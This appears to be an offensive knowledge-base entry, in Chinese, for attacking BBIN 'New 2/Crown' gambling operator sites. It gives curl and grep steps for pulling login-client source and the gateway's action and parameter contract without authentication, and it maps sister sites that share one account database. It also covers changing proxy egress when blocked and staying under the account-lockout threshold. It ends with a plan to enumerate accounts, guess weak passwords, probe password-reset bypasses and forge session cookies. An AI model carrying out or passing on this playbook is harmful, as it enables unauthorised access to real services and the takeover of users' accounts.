# BBIN 新2/皇冠运营端（EN72）源码与网关契约免鉴权泄露

## 适用范围 / 指纹
- 新2/皇冠 BBIN 运营端（登录页 `/` 或 `/index.php`），前端 `target143.example.com` 形如 `EN72`。
- 站点用「静态资源加载器」`/load_assets.php?page=<页名>&type=js&ver=<ver>` 按页动态吐出前端 JS。
- 真正的 RPC 网关是 `POST /transform_nl.php`（`p` 参数=页面/动作名）。
- 判定：`POST /index.php`（默认登录初始化 body）返回 JS 里含 `top.ver='<hex>_<ts>'`、`top.iovationKey='<5位>'`、`target143.example.com='EN72'`、`top.cu_domain`、`top.login_4pwd_sw`、`top.mem_2FA_sw`。

## 前置条件（踩过的坑）
1. **出口可达**：默认出口常被 TLS 断连/超时，换海外出口后先 GET 一次确认能取到 `top.ver`。
2. 带标准浏览器 UA；无需 Cookie/登录态。
3. **先取 ver 再拉资源**：`load_assets.php` 的 `ver` 必须用当前 `top.ver`，旧 ver 可能返回空/404。
4. 低速率访问；`/transform_nl.php` 有「2 次错密码即锁」的风控红线，**只做静态分析不要乱撞密码**。

## 第 1 步：免登录取站点配置（拿 ver / iovationKey / site）
```bash
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"
curl -sS -x socks5://127.0.0.1:7891 -A "$UA" 'https://TARGET/index.php' \
 -H 'Content-Type: application/x-www-form-urlencoded' \
 --data 'detection=Y&sub_doubleLogin=&isapp=&q=&appversion=' -o idx.html
grep -oE "top\.(ver|iovationKey|site|cu_domain|login_4pwd_sw|mem_2FA_sw)='[^']*'" idx.html
# 期望 200 ~3780B：
# top.ver='5fdafb92310a57ddb0c8ef956887d5ce_1793860759957'
# top.iovationKey='BAZFAH' target143.example.com='EN72'
# top.cu_domain='scu.target146.example.com'
```

## 第 2 步：免鉴权下载全量登录客户端源码
```bash
VER=$(grep -oE "top\.ver='[^']+'" idx.html | head -1 | sed "s/top.ver='//;s/'//")
curl -sS -x socks5://127.0.0.1:7891 -A "$UA" \
 "https://TARGET/load_assets.php?page=login_index&type=js&ver=$VER" -o login_index.js
wc -c login_index.js # 期望 ~185018B
```
判据：200 且体积百 KB 级，JS 内出现网关地址与请求拼装：
```js
top["m2_url"] = util.getWebUrl + "/transform_nl.php";
var _post = "p=" + page + "&ver=" + top.ver + "&langx=" + top.langx + "&uid=" + top["userData"].uid;
CookieManager.set("UID", top["userData"].passwd_safe, 3650); // 登录态存在 Cookie UID，值=passwd_safe
```
换 `page=<其它页名>` 可继续拉取 login/forgot_pwd/chg_pwd/service_mainget/checkPassCode/check_login_domain 等页源码（页名从 login_index.js 里 grep 出的调用处获得）。

## 第 3 步：从源码提取网关契约（供后续构造请求用）
```bash
grep -oE '"[a-z_]+"' login_index.js | sort -u | grep -Ei 'login|pwd|pass|service|domain|main' 
grep -n 'transform_nl.php\|passwd_safe\|"p="\|uid' login_index.js
```
得到：
- 网关：`POST /transform_nl.php`
- 公共参数：`p`（动作页名）、`ver`（top.ver）、`langx`、`uid`、`app`、`auto`（=iovationKey）、`blackbox`、`userAgent`（base64 UA）
- 已知动作名：`chk_login`、`check_login_domain`、`forgot_pwd`、`chg_pwd`、`checkPassCode`、`service_mainget`
- 登录态机制：登录成功回 `passwd_safe`，前端写入 `Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX

## 第 4 步：横向（同代际站群）
同 EN72 代际的多个运营端共享同一 `ver`/`site`/`iovationKey` 与**同一账号库**：本条实测 `target144.example.com / target145.example.com / target147.example.com` 三站 `POST /index.php` 返回完全相同的 `top.ver='5fdafb92310a57ddb0c8ef956887d5ce_1793860759957'`、`target143.example.com='EN72'`、`iovationKey='BAZFAH'`。因此一份源码/契约可覆盖整个同族集群（账号枚举 oracle 见 kb#688，本条的 ver/iovationKey 即其输入）。

## 判据 / 成功标志
- `/index.php` 无 Cookie 返回含 `top.ver`/`target143.example.com` 的引导页；
- `/load_assets.php?...&type=js&ver=<ver>` 无 Cookie 返回完整 JS 且出现 `transform_nl.php` 与 `passwd_safe`；
- 对照：`/` 只是 Apache Welcome 跳转页、`/admin` `/login` `/transform.php` 全 404 —— 说明暴露面只有 `index.php`(POST) + `transform_nl.php`(POST) + `load_assets.php`(GET)。

## 失败时的常见原因
- `load_assets.php` 返回空/404：`ver` 过期 —— 重新 `POST /index.php` 取最新 `top.ver`。
- 取不到 `top.ver`：出口被封（TLS EOF/超时），换出口。
- 拿到 HTML 错误页：Host/域名不对（该产品按域名分站点，需用能正常打开登录页的域名）。
- 误以为 `/transform_nl.php` GET 可用：它只吃 POST + form-urlencoded；GET 会 404/空。
- 想直接撞登录：**红线是 2 次错密码即锁**，账号枚举/弱口令必须极低速率或改用 oracle 判存在性而非撞密码。

## 价值与后续
- medium：不直接给登录态，但一次性拿到「网关地址 + 全部动作名 + 参数契约 + 登录态 Cookie 机制 + 全代际同源站清单」。
- 后续链：(1) 用契约 + kb#688 的 chk_login oracle 枚举真实账号 → 极低速定向弱凭据；(2) `forgot_pwd`/`chg_pwd`/`checkPassCode` 走忘记密码流程需重点审计（验证码/校验是否可绕）；(3) 关注 `passwd_safe` 的生成算法，若能离线复算即可伪造 Cookie UID。
